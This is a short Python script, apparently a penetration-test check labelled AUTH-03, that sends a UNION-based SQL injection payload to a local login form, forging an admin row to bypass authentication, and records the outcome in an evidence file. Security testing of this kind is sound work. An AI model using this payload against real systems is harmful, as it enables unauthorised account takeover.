import requests
from datetime import datetime

URL = "http://127.0.0.1:5000/login"
PAYLOAD = ("' UNION SELECT 1,'admin','a@a.com',"
           "'pbkdf2:md5:1$h$2821f04b1ab9e0764bf6b50de9df600c','admin' --")

r = requests.post(
    URL,
    data={"identity": PAYLOAD, "password": "Member3Pwn2026!"},
    allow_redirects=True,
)

logged_in_as_admin = "Operations Hub" in r.text
has_invalid_msg = "Invalid credentials" in r.text

line = (f"Payload: {PAYLOAD}\n"
        f"Status: {r.status_code}\n"
        f"Logged in as admin via injection: {logged_in_as_admin}\n"
        f"Shows invalid credentials message: {has_invalid_msg}\n")

print(line)

with open("evidence_AUTH-03_result.txt", "w", encoding="utf-8") as f:
    f.write(f"AUTH-03 - SQL Injection on /login\n")
    f.write(f"Tested: {datetime.now().isoformat()}\n")
    f.write(f"Target: {URL}\n\n")
    f.write(line)

print("Saved to evidence_AUTH-03_result.txt")